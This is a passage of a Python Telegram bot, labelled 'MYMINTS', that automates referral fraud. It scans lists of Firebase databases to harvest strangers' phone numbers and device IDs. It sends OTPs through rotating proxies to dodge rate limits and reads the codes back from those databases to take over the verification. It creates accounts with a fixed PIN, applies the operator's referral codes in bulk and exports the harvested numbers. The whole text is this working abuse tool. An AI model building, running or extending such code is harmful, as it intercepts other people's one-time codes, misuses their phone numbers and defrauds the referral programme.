    return "fail", None


def verify_otp(ctx, phone, otp, proxy):
    for attempt in range(1, VERIFY_MAX_ATTEMPTS + 1):
        try:
            _, d = api_post("/api/v1/otp/mobile/verify", proxy, {"mobile": phone, "otp": otp})
            if not d.get("success"):
                msg = _msg(d).lower()
                log(ctx, f"[VERIFY] ✗ {msg[:70]}", "VERIFY")
                if any(x in msg for x in ("invalid", "wrong", "expire", "used")):
                    return None, None, False
                time.sleep(VERIFY_RETRY_DELAY)
                continue
            data = d.get("data") if isinstance(d.get("data"), dict) else {}
            return data.get("token"), data.get("mpin_setup_token"), "mpin_setup_token" in data
        except Exception as e:
            log(ctx, f"[VERIFY] ✗ try {attempt}/{VERIFY_MAX_ATTEMPTS}: {type(e).__name__}", "VERIFY")
            time.sleep(VERIFY_RETRY_DELAY)
    return None, None, False


def set_mpin(mpin_token, proxy):
    try:
        _, d = api_post("/api/v1/auth/mpin", proxy, {"mpin": "1234"}, token=mpin_token)
        return bool(d.get("success"))
    except Exception:
        return False


def apply_referral(ctx, token, code, proxy) -> str:
    for attempt in range(1, REFERRAL_MAX_ATTEMPTS + 1):
        try:
            _, d = api_post("/api/v1/users/apply-referral-code", proxy, {"code": code}, token=token)
            if d.get("success"):
                log(ctx, f"[REFERRAL] ✓ applied code={code}", "REFERRAL")
                return "success"
            msg = _msg(d).lower()
            if "already" in msg:
                log(ctx, f"[REFERRAL] ⚠ already applied (code={code})", "REFERRAL")
                return "already"
            log(ctx, f"[REFERRAL] ✗ try {attempt} code={code} {msg[:60]}", "REFERRAL")
            if any(x in msg for x in ("invalid", "expire", "not exist", "used", "limit")):
                return "failed"
            time.sleep(VERIFY_RETRY_DELAY)
        except Exception as e:
            log(ctx, f"[REFERRAL] ✗ try {attempt}: {type(e).__name__}", "REFERRAL")
            time.sleep(VERIFY_RETRY_DELAY)
    return "failed"


def do_refer(ctx, phone, otp, device_id, fb_url, proxy, raw_proxy):
    uid = ctx.uid
    token, mpin_token, is_new = verify_otp(ctx, phone, otp, proxy)
    if not token:
        bump(ctx, "verify_fail")
        mark_used(phone, "verify_fail", uid, device_id, fb_url, proxy=raw_proxy)
        return "fail", "OTP verify failed"
    if not is_new:
        log(ctx, f"[ACCOUNT] 👤 old account: {phone}", "ACCOUNT")
        bump(ctx, "old_account")
        mark_used(phone, "old", uid, device_id, fb_url, proxy=raw_proxy)
        return "old", "Old account, skipped"

    log(ctx, f"[ACCOUNT] 🆕 new account: {phone}", "ACCOUNT")
    if mpin_token:
        set_mpin(mpin_token, proxy)
        time.sleep(0.5)

    code = next_code(uid)
    if not code:
        return "fail", "No referral code"
    res = apply_referral(ctx, token, code, proxy)
    if res == "success":
        bump(ctx, "success")
        bump_ref(uid, code)
        mark_used(phone, "success", uid, device_id, fb_url, proxy=raw_proxy, referral_code=code)
        return "success", f"Referral applied ✓ ({code})"
    if res == "already":
        bump(ctx, "already_applied")
        mark_used(phone, "already", uid, device_id, fb_url, proxy=raw_proxy, referral_code=code)
        return "already", f"Already applied ({code})"
    bump(ctx, "apply_fail")
    mark_used(phone, "fail", uid, device_id, fb_url, proxy=raw_proxy, referral_code=code)
    return "fail", f"Apply failed ({code})"


# ─────────────────────────────────────────────────────────────
# 6. PER-NUMBER PIPELINE + SCAN LOOP
# ─────────────────────────────────────────────────────────────
def process_phone(ctx, phone, device_id, fb_url) -> bool:
    uid = ctx.uid
    if is_number_used(phone):
        with storage_lock:
            st = (used_db.get(phone) or {}).get("status", "?")
        log(ctx, f"[SKIP] {phone} status={st}", "SKIP")
        return False

    order = proxy_order_for(ctx, phone)
    if not order:
        log(ctx, f"[!] {phone}: no proxy configured", "ERROR")
        return False
    with ctx.lock:
        ctx.st["current"] = phone
    log(ctx, f"[*] {phone} | dev={device_id[:12]} | proxies={len(order)} (try max {MAX_SEND_PROXIES})", "WORK")

    res, raw_proxy = send_otp_rotating(ctx, phone, order)
    if res == "limit":
        log(ctx, f"[LIMIT] {phone}: daily OTP limit, permanent skip", "LIMIT")
        bump(ctx, "otp_limit")
        mark_used(phone, "limit", uid, device_id, fb_url, proxy=order[0])
        return False
    if res != "ok":
        bump(ctx, "otp_send_fail")
        mark_used(phone, "otp_send_fail", uid, device_id, fb_url, proxy=order[0])
        return False
    # OTP jis proxy se gaya, wahi bind (verify / timeout / retry usi se)
    proxy = _session_proxy(raw_proxy, phone)

    before = int(time.time() * 1000)
    time.sleep(2)
    otp = fb_poll_otp(ctx, fb_url, phone, device_id, before)
    if not otp:
        log(ctx, f"[TIMEOUT] OTP not received for {phone}; 1h cooldown, same proxy only", "TIMEOUT")
        bump(ctx, "otp_timeout")
        mark_used(phone, "otp_timeout", uid, device_id, fb_url, proxy=raw_proxy)
        return False

    status, _ = do_refer(ctx, phone, otp, device_id, fb_url, proxy, raw_proxy)
    return status == "success"


def run_queue(ctx, numbers):
    total = len(numbers)
    with ctx.lock:
        ctx.st.update(q_total=total, q_done=0)
    log(ctx, f"[QUEUE] {total} numbers, reg workers={ctx.reg_lim.n}", "QUEUE")
    done, dl = [0], threading.Lock()

    def job(phone, meta):
        if ctx.stop.is_set():
            return
        ctx.reg_lim.acquire()
        try:
            if not ctx.stop.is_set():
                process_phone(ctx, phone, meta["device_id"], meta["fb_url"])
        except Exception as e:
            log(ctx, f"[ERROR] {phone}: {e}", "ERROR")
        finally:
            ctx.reg_lim.release()
        with dl:
            done[0] += 1
            d = done[0]
        with ctx.lock:
            ctx.st["q_done"] = d
        log(ctx, f"[PROGRESS] {d}/{total}", "PROGRESS")
        time.sleep(BATCH_COOLDOWN)

    with ThreadPoolExecutor(max_workers=min(total, MAX_REG_WORKERS)) as ex:
        list(ex.map(lambda kv: job(*kv), numbers.items()))
    with ctx.lock:
        ctx.st["current"] = ""


def scan_one_firebase(ctx, fb):
    fb = (fb or "").strip().rstrip("/")
    if not fb.startswith("http"):
        return
    with ctx.lock:
        ctx.st["active_fb"] = fb
    log(ctx, f"[FIREBASE] scanning {fb}", "FIREBASE")
    found = scan_firebase(ctx, fb)
    if not found:
        return
    fresh = {p: m for p, m in found.items() if not is_number_used(p)}
    if len(found) - len(fresh):
        log(ctx, f"[SKIP] {len(found) - len(fresh)} already in used DB", "SKIP")
    if fresh:
        log(ctx, f"[+] {len(fresh)} fresh numbers", "FIREBASE")
        run_queue(ctx, fresh)


def _scan_main(ctx, resume):
    r = U(ctx.uid)
    urls = list(r["firebases"])
    start = r.get("last_index", 0) if resume else 0
    if start >= len(urls):
        start = 0
    with ctx.lock:
        ctx.st.update(running=True, total_fb=len(urls), done_fb=start, active_fb="")
    log(ctx, f"[SCAN] start #{start + 1}/{len(urls)} ({'resume' if resume else 'fresh'})", "SCAN")

    completed, prefix = set(), start

    def gated(idx, url):
        ctx.scan_lim.acquire()
        try:
            if not ctx.stop.is_set():
                scan_one_firebase(ctx, url)
        finally:
            ctx.scan_lim.release()
        return idx

    with ThreadPoolExecutor(max_workers=MAX_SCAN_WORKERS) as ex:
        futs = [ex.submit(gated, i, urls[i]) for i in range(start, len(urls))]
        for f in as_completed(futs):
            try:
                idx = f.result()
            except Exception as e:
                log(ctx, f"[SCAN] error: {e}", "ERROR")
                continue
            completed.add(idx)
            nonlocal_prefix = prefix
            while nonlocal_prefix in completed:
                nonlocal_prefix += 1
            prefix = nonlocal_prefix
            r["last_index"] = prefix
            save()
            with ctx.lock:
                ctx.st["done_fb"] += 1
            log(ctx, f"[FIREBASE] done ({ctx.st['done_fb']}/{len(urls)})", "FIREBASE")

    with ctx.lock:
        ctx.st.update(running=False, active_fb="", current="")
    if ctx.stop.is_set():
        log(ctx, f"[SCAN] ⏸ stopped at #{prefix + 1}", "SCAN")
    else:
        log(ctx, f"[SCAN] ✅ all {len(urls)} Firebases done", "SCAN")


def start_scan(uid, resume=False):
    ctx = C(uid)
    with ctx.lock:
        if ctx.st["running"]:
            return False, "Scanner is already running"
    r = U(uid)
    if not r["proxies"]:
        return False, "Add proxy first"
    if not r["referral_codes"]:
        return False, "Add referral code first"
    if not r["firebases"]:
        return False, "Add Firebase first"
    ctx.stop.clear()
    ctx.thread = threading.Thread(target=_scan_main, args=(ctx, resume), daemon=True)
    ctx.thread.start()
    return True, "Scan started"


def stop_scan(uid) -> bool:
    ctx = C(uid)
    with ctx.lock:
        running = ctx.st["running"]
    if running:
        ctx.stop.set()
        log(ctx, "[ACTION] stop requested", "ACTION")
    return running


# ─────────────────────────────────────────────────────────────
# 7. MANUAL REGISTRATION (same proxy for OTP + verify)
# ─────────────────────────────────────────────────────────────
# ─── MY NUMBERS: export / import / reset (sirf apne numbers) ───
PERMANENT_LIST_HEADER = "phone,status,referral_code,ts"


def export_permanent_txt(uid) -> bytes:
    """Sirf permanent (success / old / already / limit) numbers, ek line per number."""
    lines = [PERMANENT_LIST_HEADER]
    with storage_lock:
        for phone, v in used_db.items():
            if v.get("owner") == str(uid) and v.get("status") in PERMANENT_STATUSES:
                lines.append(f"{phone},{v.get('status')},{v.get('referral_code', '')},{v.get('ts', 0)}")
    return ("\n".join(lines) + "\n").encode("utf-8")


def import_numbers(uid, text):
    """
    Line format: phone  ya  phone,status  (export wala format bhi chalega).
    Permanent status wale existing numbers overwrite nahi honge.
    Returns (added, skipped).
    """
    added = skipped = 0
    with storage_lock:
        for line in re.split(r'[\r\n]+', text or ""):
            parts = [x.strip() for x in re.split(r'[,\s|;]+', line) if x.strip()]
            if not parts or parts[0].lower() == "phone":
                continue
            phone = _clean_num(parts[0])
            if not phone:
                skipped += 1
                continue
            prev = used_db.get(phone) or {}
            if prev.get("status") in PERMANENT_STATUSES:
                skipped += 1
                continue
            status = parts[1] if len(parts) > 1 and parts[1] in PERMANENT_STATUSES else "imported"
            used_db[phone] = {"status": status, "owner": str(uid), "device_id": "import",
                              "fb_url": "", "ts": int(time.time())}
            added += 1
    save()
    return added, skipped


def reset_temp_numbers(uid) -> int:
    """Sirf apne TEMP (failed) numbers hatao: otp_send_fail, otp_timeout, fail, verify_fail. Permanent safe."""
    with storage_lock:
        rm = [p for p, v in used_db.items()
              if v.get("owner") == str(uid) and v.get("status") in TEMP_STATUSES]
        for p in rm:
            del used_db[p]
    save()
    return len(rm)


def extract_only(uid, chat_id):
    """Sirf number nikalna (OTP nahi). Result txt bhejta hai. Background mein."""
    ctx = C(uid)
    with ctx.lock:
        if ctx.st["running"] or ctx.st.get("extracting"):
            return False, "Scan ya extraction already chal raha hai"
        ctx.st["extracting"] = True
    ctx.stop.clear()

    def job():
        rows = []
        try:
            for fb in list(U(uid)["firebases"]):
                if ctx.stop.is_set():
                    break
                found = scan_firebase(ctx, fb)
                for phone, meta in found.items():
                    rows.append((phone, meta["device_id"], fb, is_number_used(phone)))
            seen, lines = set(), ["phone,device_id,firebase,already_used"]
            for phone, dev, fb, used in rows:
                if phone in seen:
                    continue
                seen.add(phone)
                lines.append(f"{phone},{dev},{fb},{'yes' if used else 'no'}")
            buf = io.BytesIO(("\n".join(lines) + "\n").encode("utf-8"))
            buf.name = "extracted_numbers.txt"
            bot.send_document(chat_id, buf,
                              caption=f"🔍 {len(seen)} unique numbers extracted (no OTP sent).")
            log(ctx, f"[EXTRACT] {len(seen)} numbers", "EXTRACT")
        except Exception as e:
            log(ctx, f"[EXTRACT] error: {e}", "ERROR")
            bot.send_message(chat_id, f"❌ Extraction error: {html.escape(str(e))}")
        finally:
            with ctx.lock:
                ctx.st["extracting"] = False

    threading.Thread(target=job, daemon=True).start()
    return True, "Extraction started"


def manual_send_otp(uid, raw):
    phone = _clean_num(raw)
    if not phone:
        return False, "Invalid mobile (10 digits, starts with 6-9)", None
    ctx = C(uid)
    order = proxy_order_for(ctx, phone)
    if not order:
        return False, "Add proxy first", None
    log(ctx, f"[MANUAL] OTP → {phone}", "MANUAL")
    status, raw_proxy = send_otp_rotating(ctx, phone, order)
    if status == "ok":
        ctx.manual[phone] = {"proxy": _session_proxy(raw_proxy, phone), "raw": raw_proxy, "ts": time.time()}
        return True, "OTP sent", phone
    if status == "limit":
        return False, "Today's OTP limit reached for this number", phone
    return False, "OTP send failed (see logs)", phone


def manual_verify(uid, phone, otp):
    ctx = C(uid)
    s = ctx.manual.get(phone)
    if not s or time.time() - s["ts"] > MANUAL_SESSION_TTL:
        ctx.manual.pop(phone, None)
        return "fail", "Session expired, send OTP again"
    status, msg = do_refer(ctx, phone, otp, "manual", "manual", s["proxy"], s["raw"])
    if status != "fail":
        ctx.manual.pop(phone, None)
    return status, msg


# ─────────────────────────────────────────────────────────────
# 9. TELEGRAM BOT (every user, own private setup, inline buttons)
# ─────────────────────────────────────────────────────────────
bot = None
user_input_state = {}          # uid -> str | dict
live_view_tokens = {}


def _b(text, cb):
    return types.InlineKeyboardButton(text, callback_data=cb)


def dash_text(uid) -> str:
    ctx = C(uid)
    r = U(uid)
    with ctx.lock:
        st = dict(ctx.st)
    with storage_lock:
        owned = [v for v in used_db.values() if v.get("owner") == str(uid)]
    s = r["stats"]
    counts = {}
    for v in owned:
        counts[v.get("status", "?")] = counts.get(v.get("status", "?"), 0) + 1
    if st["running"]:
        status = "🟢 RUNNING"
    elif 0 < r["last_index"] < len(r["firebases"]):
        status = "⏸️ PAUSED (resumable)"
    else:
        status = "⚪ IDLE"
    codes = ", ".join(html.escape(c) for c in r["referral_codes"]) or "NONE"
    txt = (
        "<b>🚀 MYMINTS: DASHBOARD</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        f"<b>Status:</b> {status}\n"
        f"<b>Referral codes ({len(r['referral_codes'])}):</b> <code>{codes}</code>\n"
        f"<b>Proxies:</b> {len(r['proxies'])}\n"
        f"<b>Firebases:</b> {len(r['firebases'])}\n"
        f"<b>Workers:</b> scan={r['workers']['scan_workers']} | reg={r['workers']['registration_workers']}\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        f"<b>Firebase progress:</b> {st['done_fb']}/{st['total_fb']}\n"
    )
    if st["active_fb"]:
        txt += f"Active: <code>{html.escape(st['active_fb'][:45])}</code>\n"
    if st["running"] and st["current"]:
        txt += f"Current number: <code>{st['current']}</code> (queue {st['q_done']}/{st['q_total']})\n"
    txt += (
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        "<b>📊 Results</b>\n"
        f"✅ Success: {s.get('success', 0)}\n"
        f"👤 Old accounts: {s.get('old_account', 0)}\n"
        f"⚠️ Already applied: {s.get('already_applied', 0)}\n"
        f"🚫 OTP limit: {s.get('otp_limit', 0)}\n"
        f"⏳ OTP timeout: {s.get('otp_timeout', 0)}\n"
        f"❌ OTP send fail: {s.get('otp_send_fail', 0)}\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        f"<b>📱 Your numbers:</b> {len(owned)} | success {counts.get('success', 0)} | old {counts.get('old', 0)}\n"
    )
    return txt


def kb_main(uid):
    ctx = C(uid)
    r = U(uid)
    with ctx.lock:
        running = ctx.st["running"]
    last = r["last_index"]
    can_resume = (not running) and 0 < last < len(r["firebases"])
    mk = types.InlineKeyboardMarkup(row_width=2)
    if running:
        mk.row(_b("⏹️ Stop Scan", "act_stop"))
    elif can_resume:
        mk.row(_b(f"▶️ Resume (#{last + 1})", "act_resume"), _b("🔄 Fresh Scan", "act_start"))
    else:
        mk.row(_b("▶️ Start Scan", "act_start"))
    mk.row(_b("📊 Dashboard", "nav_dash"), _b("📋 Live Logs", "nav_logs"))
    mk.row(_b("📲 Manual Register", "nav_manual"))
    mk.row(_b("🔥 Firebase Manage", "nav_fb"), _b("🌐 Proxy Manage", "nav_proxy"))
    mk.row(_b("🎯 Referral Codes", "nav_ref"), _b("📱 My Numbers", "nav_used"))
    mk.row(_b("👥 Worker Settings", "nav_workers"), _b("🔄 Refresh", "nav_dash"))
    mk.row(_b("♻️ Full Reset (my setup)", "reset_ask"))
    return mk


def logs_text(uid) -> str:
    lines = list(C(uid).logs)[-25:]
    body = html.escape("\n".join(lines) if lines else "No logs yet.")
    if len(body) > 3500:
        body = body[-3500:]
    return f"<b>📋 LIVE LOGS</b> 🔄 auto-update\n<pre>{body}</pre>"


def start_live_logs(uid, chat_id, msg_id):
    key = (chat_id, msg_id)
    token = object()
    live_view_tokens[key] = token
    mk = types.InlineKeyboardMarkup()
    mk.add(_b("⏹ Stop Live", "logs_stop"), _b("🔙 Dashboard", "nav_dash"))

    def loop():
        last, started = None, time.time()
        while live_view_tokens.get(key) is token and time.time() - started < 1800:
            txt = logs_text(uid)
            if txt != last:
                try:
                    bot.edit_message_text(txt, chat_id, msg_id, reply_markup=mk)
                    last = txt
                except Exception as e:
                    if "not modified" not in str(e).lower():
                        break
            time.sleep(LIVE_LOG_REFRESH_SEC)
        if live_view_tokens.get(key) is token:
            live_view_tokens.pop(key, None)

    threading.Thread(target=loop, daemon=True).start()


def send_dash(chat_id, uid):
    bot.send_message(chat_id, dash_text(uid), reply_markup=kb_main(uid))


def prompt_setup(chat_id, uid):
    """Koi forced step-by-step setup nahi. Bas dashboard; user buttons se khud setup kare."""
    user_input_state.pop(uid, None)
    send_dash(chat_id, uid)


def _edit(call, text, mk=None):
    try:
        bot.edit_message_text(text, call.message.chat.id, call.message.message_id, reply_markup=mk)
    except Exception:
        bot.send_message(call.message.chat.id, text, reply_markup=mk)


def setup_telegram_bot():
    global bot
    if not telebot:
        print("[TELEGRAM] pyTelegramBotAPI not installed. pip install pyTelegramBotAPI")
        return None
    if not TELEGRAM_BOT_TOKEN:
        print("[TELEGRAM] BOT_TOKEN missing. Bot disabled.")
        return None

    bot = telebot.TeleBot(TELEGRAM_BOT_TOKEN, parse_mode="HTML")

    @bot.message_handler(commands=["start", "menu", "dashboard"])
    def cmd_start(m):
        user_input_state.pop(m.from_user.id, None)
        prompt_setup(m.chat.id, m.from_user.id)

    @bot.message_handler(commands=["cancel"])
    def cmd_cancel(m):
        user_input_state.pop(m.from_user.id, None)
        bot.send_message(m.chat.id, "❌ Cancelled.")
        send_dash(m.chat.id, m.from_user.id)

    @bot.message_handler(commands=["logs"])
    def cmd_logs(m):
        msg = bot.send_message(m.chat.id, logs_text(m.from_user.id))
        start_live_logs(m.from_user.id, m.chat.id, msg.message_id)

    @bot.message_handler(commands=["stop"])
    def cmd_stop(m):
        ok = stop_scan(m.from_user.id)
        bot.send_message(m.chat.id, "⏹️ Stop requested. Finishing current number..." if ok
                         else "ℹ️ Scanner is not running.", reply_markup=kb_main(m.from_user.id))

    @bot.message_handler(content_types=["document"])
    def on_doc(m):
        uid = m.from_user.id
        st = user_input_state.get(uid)
        info = bot.get_file(m.document.file_id)
        content = bot.download_file(info.file_path).decode("utf-8", errors="ignore")
        if st == "import_numbers":
            user_input_state.pop(uid, None)
            added, skipped = import_numbers(uid, content)
            bot.reply_to(m, f"✅ Imported {added} | skipped {skipped}", reply_markup=kb_main(uid))
            return
        if st == "upload_fb_txt":
            added, total = add_firebases(uid, content)
        elif st == "upload_proxy_txt":
            added, total = add_proxies(uid, content)
        else:
            # auto-detect: file ke content se Firebase + proxy dono detect
            fb_added, fb_total = add_firebases(uid, content)
            px_added, px_total = add_proxies(uid, content)
            user_input_state.pop(uid, None)
            bot.reply_to(m, f"✅ Auto-detected: {fb_added} Firebase, {px_added} proxy.\n"
                            f"Totals: Firebase {fb_total} | Proxy {px_total}")
            prompt_setup(m.chat.id, uid)
            return
        user_input_state.pop(uid, None)
        bot.reply_to(m, f"✅ Imported {added}. Total: {total}")
        prompt_setup(m.chat.id, uid)

    @bot.message_handler(func=lambda m: True)
    def on_text(m):
        uid = m.from_user.id
        chat = m.chat.id
        text = (m.text or "").strip()
        st = user_input_state.get(uid)

        if text.lower() in ("/cancel", "cancel"):
            user_input_state.pop(uid, None)
            bot.send_message(chat, "❌ Cancelled.")
            send_dash(chat, uid)
            return

        # ── dict states ───────────────────────────────────
        if isinstance(st, dict):
            kind = st.get("kind")
            if kind == "fb_collect":
                if text.upper() == "DONE":
                    added, total = add_firebases(uid, "\n".join(st.get("buf", [])))
                    user_input_state.pop(uid, None)
                    bot.send_message(chat, f"✅ Saved {added} Firebase. Total: {total}")
                    prompt_setup(chat, uid)
                    return
                urls = detect_firebases(text)
                if urls:
                    st.setdefault("buf", []).extend(urls)
                    bot.send_message(chat, f"➕ {len(urls)} detected (collected {len(st['buf'])}). "
                                           "Send more or type DONE.")
                else:
                    bot.send_message(chat, "❌ No Firebase URL found (https…com / https…app). Send again or DONE.")
                return
            if kind == "proxy_collect":
                if text.upper() == "DONE":
                    added, total = add_proxies(uid, "\n".join(st.get("buf", [])))
                    user_input_state.pop(uid, None)
                    bot.send_message(chat, f"✅ Saved {added} proxy. Total: {total}",
                                     reply_markup=kb_main(uid))
                    return
                found = _proxy_tokens(text)
                if found:
                    st.setdefault("buf", []).append(text)
                    bot.send_message(chat, f"➕ {len(found)} proxy detected (collected {len(st['buf'])} "
                                           "message(s)). Send more or type DONE.")
                else:
                    bot.send_message(chat, "❌ Valid proxy nahi mila. Format: <code>ip:port</code> ya "
                                           "<code>host:port:user:pass</code>, per line ek. DONE to save.")
                return
            if kind == "manual_phone":
                user_input_state[uid] = {"kind": "manual_wait"}
                bot.reply_to(m, "📤 Sending OTP through your proxy...")

                def _send():
                    ok, msg, phone = manual_send_otp(uid, text)
                    if ok:
                        user_input_state[uid] = {"kind": "manual_otp", "phone": phone}
                        bot.send_message(chat, f"✅ OTP sent to <code>{phone}</code>. Send the OTP now (3 min).")
                    else:
                        user_input_state.pop(uid, None)
                        bot.send_message(chat, f"❌ {html.escape(msg)}", reply_markup=kb_main(uid))

                threading.Thread(target=_send, daemon=True).start()
                return
            if kind == "manual_otp":
                otp = re.sub(r'\D', '', text)
                if len(otp) < 4:
                    bot.reply_to(m, "❌ Send a valid OTP or /cancel.")
                    return
                phone = st["phone"]
                bot.reply_to(m, "🔐 Verifying + applying referral...")

                def _verify():
                    status, msg = manual_verify(uid, phone, otp)
                    if status != "fail" or "expired" in msg.lower():
                        user_input_state.pop(uid, None)
                    icon = "✅" if status == "success" else "ℹ️"
                    bot.send_message(chat, f"{icon} <code>{phone}</code> → <b>{status}</b>\n{html.escape(msg)}",
                                     reply_markup=kb_main(uid))

                threading.Thread(target=_verify, daemon=True).start()
                return
            if kind == "manual_wait":
                bot.reply_to(m, "⏳ OTP is being sent, please wait.")
                return
            return

        # ── idle: Firebase auto-detect ────────────────────
        if st is None:
            if detect_firebases(text):
                added, total = add_firebases(uid, text)
                bot.send_message(chat, f"✅ Auto-detected {added} Firebase. Total: {total}",
                                 reply_markup=kb_main(uid))
            elif _proxy_tokens(text):
                added, total = add_proxies(uid, text)
                bot.send_message(chat, f"✅ Auto-detected {added} proxy. Total: {total}",
                                 reply_markup=kb_main(uid))
            else:
                send_dash(chat, uid)
            return

        # ── onboarding + add/del states ───────────────────
        if st in ("ob_proxy", "add_proxy_text"):
            added, total = add_proxies(uid, text)
            if added == 0:
                bot.send_message(chat, "❌ No valid proxy found. Send again or /cancel.")
                return
            user_input_state.pop(uid, None)
            bot.send_message(chat, f"✅ Added {added} proxy. Total: {total}")
            prompt_setup(chat, uid)
            return

        if st in ("ob_ref", "add_ref_text"):
            if not U(uid)["proxies"]:
                user_input_state.pop(uid, None)
                bot.send_message(chat, "❌ Add a proxy first (Proxy Manage).")
                return
            codes = [c for c in dict.fromkeys(_clean_code(t) for t in re.split(r'[\s,;]+', text)) if c]
            if not codes:
                bot.send_message(chat, "❌ No code found. Send again or /cancel.")
                return
            user_input_state.pop(uid, None)
            bot.send_message(chat, f"🔍 Validating {len(codes)} code(s)...")

            def _validate():
                valid = [c for c in codes if validate_referral(uid, c)]
                invalid = [c for c in codes if c not in valid]
                added = add_codes(uid, valid)
                msg = f"✅ Added {added} code(s). Total: {len(U(uid)['referral_codes'])}"
                if invalid:
                    msg += "\n❌ Invalid: " + ", ".join(html.escape(c) for c in invalid)
                bot.send_message(chat, msg)
                prompt_setup(chat, uid)

            threading.Thread(target=_validate, daemon=True).start()
            return

        if st in ("wk_in_scan", "wk_in_reg"):
            user_input_state.pop(uid, None)
            kind = "scan" if st == "wk_in_scan" else "reg"
            mx = MAX_SCAN_WORKERS if kind == "scan" else MAX_REG_WORKERS
            try:
                v = int(text)
            except ValueError:
                bot.send_message(chat, "❌ Number bhejo (jaise 10).", reply_markup=kb_main(uid))
                return
            if not (1 <= v <= mx):
                bot.send_message(chat, f"❌ 1 se {mx} ke beech number bhejo.", reply_markup=kb_main(uid))
                return
            new = set_worker(uid, kind, v)
            bot.send_message(chat, f"✅ {kind} workers = {new}", reply_markup=kb_main(uid))
            return

        if st == "skip_in":
            user_input_state.pop(uid, None)
            try:
                v = int(text)
            except ValueError:
                bot.send_message(chat, "❌ Number bhejo (jaise 150).", reply_markup=kb_main(uid))
                return
            if v < 1:
                bot.send_message(chat, "❌ 1 ya usse zyada number bhejo.", reply_markup=kb_main(uid))
                return
            new = set_online_skip_limit(uid, v)
            bot.send_message(chat, f"✅ Online skip limit = {new}", reply_markup=kb_main(uid))
            return

        if st == "import_numbers":
            user_input_state.pop(uid, None)
            added, skipped = import_numbers(uid, text)
            bot.send_message(chat, f"✅ Imported {added} | skipped {skipped}", reply_markup=kb_main(uid))
            return

        if st in ("upload_fb_txt", "add_fb_text"):
            added, total = add_firebases(uid, text)
            user_input_state.pop(uid, None)
            bot.send_message(chat, f"✅ Added {added}. Total: {total}")
            prompt_setup(chat, uid)
            return

        if st == "upload_proxy_txt":
            added, total = add_proxies(uid, text)
            user_input_state.pop(uid, None)
            bot.send_message(chat, f"✅ Added {added} proxy. Total: {total}")
            prompt_setup(chat, uid)
            return

        if st == "del_fb_index":
            user_input_state.pop(uid, None)
            r = U(uid)
            try:
                idx = int(text) - 1
            except ValueError:
                bot.send_message(chat, "❌ Invalid number.", reply_markup=kb_main(uid))
                return
            with storage_lock:
                if 0 <= idx < len(r["firebases"]):
                    rem = r["firebases"].pop(idx)
                    ok = True
                else:
                    ok = False
            save()
            bot.send_message(chat, f"🗑️ Removed: <code>{html.escape(rem[:40])}</code>" if ok else "❌ Out of range.",
                             reply_markup=kb_main(uid))
            return

        if st == "del_proxy_index":
            user_input_state.pop(uid, None)
            r = U(uid)
            try:
                idx = int(text) - 1
            except ValueError:
                bot.send_message(chat, "❌ Invalid number.", reply_markup=kb_main(uid))
                return
            with storage_lock:
                if 0 <= idx < len(r["proxies"]):
                    rem = r["proxies"].pop(idx)
                    ok = True
                else:
                    ok = False
            save()
            bot.send_message(chat, f"🗑️ Removed proxy: <code>{html.escape(_mask(rem))}</code>" if ok
                             else "❌ Out of range.", reply_markup=kb_main(uid))
            return

        if st == "del_ref_index":
            user_input_state.pop(uid, None)
            r = U(uid)
            try:
                idx = int(text) - 1
            except ValueError:
                bot.send_message(chat, "❌ Invalid number.", reply_markup=kb_main(uid))
                return
            with storage_lock:
                if 0 <= idx < len(r["referral_codes"]):
                    rem = r["referral_codes"].pop(idx)
                    ok = True
                else:
                    ok = False
            save()
            bot.send_message(chat, f"🗑️ Removed: <code>{html.escape(rem)}</code>" if ok else "❌ Out of range.",
                             reply_markup=kb_main(uid))
            return

        user_input_state.pop(uid, None)
        send_dash(chat, uid)

    # ── inline callbacks (same layout as before) ─────────
    @bot.callback_query_handler(func=lambda c: True)
    def on_cb(call):
        uid = call.from_user.id
        chat = call.message.chat.id
        msg_id = call.message.message_id
        d = call.data

        if d not in ("nav_logs", "logs_stop"):
            live_view_tokens.pop((chat, msg_id), None)

        if d == "nav_dash":
            user_input_state.pop(uid, None)
            _edit(call, dash_text(uid), kb_main(uid))
            bot.answer_callback_query(call.id)

        elif d == "act_start":
            ok, msg = start_scan(uid, resume=False)
            if not ok:
                bot.answer_callback_query(call.id, msg, show_alert=True)
                return
            bot.answer_callback_query(call.id, "🚀 Scan started")
            time.sleep(0.8)
            _edit(call, dash_text(uid), kb_main(uid))

        elif d == "act_resume":
            ok, msg = start_scan(uid, resume=True)
            bot.answer_callback_query(call.id, msg if not ok else "▶️ Resuming")
            time.sleep(0.8)
            _edit(call, dash_text(uid), kb_main(uid))

        elif d == "act_stop":
            ok = stop_scan(uid)
            bot.answer_callback_query(call.id, "⏹️ Stopping after current number" if ok else "Not running",
                                      show_alert=ok)
            time.sleep(0.8)
            _edit(call, dash_text(uid), kb_main(uid))

        elif d == "nav_logs":
            bot.answer_callback_query(call.id)
            start_live_logs(uid, chat, msg_id)

        elif d == "logs_stop":
            live_view_tokens.pop((chat, msg_id), None)
            bot.answer_callback_query(call.id, "Live stopped")
            _edit(call, dash_text(uid), kb_main(uid))

        elif d == "nav_fb":
            user_input_state.pop(uid, None)
            r = U(uid)
            txt = f"<b>🔥 FIREBASE MANAGE</b>\nSaved: <b>{len(r['firebases'])}</b>\n\nChoose an action:"
            mk = types.InlineKeyboardMarkup(row_width=2)
            mk.row(_b("➕ Add URL(s)", "fb_add"), _b("📁 Upload .txt", "fb_upload"))
            mk.row(_b("👁️ View List", "fb_view"), _b("🗑️ Remove One", "fb_del"))
            mk.row(_b("🧹 Clear All", "fb_clear"), _b("🏥 Check Firebases", "fb_check"))
            mk.row(_b("🔍 Extract Numbers (no OTP)", "fb_extract"))
            mk.row(_b("🔙 Back to Menu", "nav_dash"))
            _edit(call, txt, mk)
            bot.answer_callback_query(call.id)

        elif d == "fb_add":
            user_input_state[uid] = {"kind": "fb_collect", "buf": []}
            mk = types.InlineKeyboardMarkup().add(_b("❌ Cancel", "nav_fb"))
            _edit(call, "✍️ Send Firebase URL(s). Multiple messages OK. Type <b>DONE</b> to save, or /cancel.", mk)
            bot.answer_callback_query(call.id)

        elif d == "fb_upload":
            user_input_state[uid] = "upload_fb_txt"
            mk = types.InlineKeyboardMarkup().add(_b("❌ Cancel", "nav_fb"))
            _edit(call, "📁 Upload your Firebase <b>.txt</b> now, or paste the text. /cancel to stop.", mk)
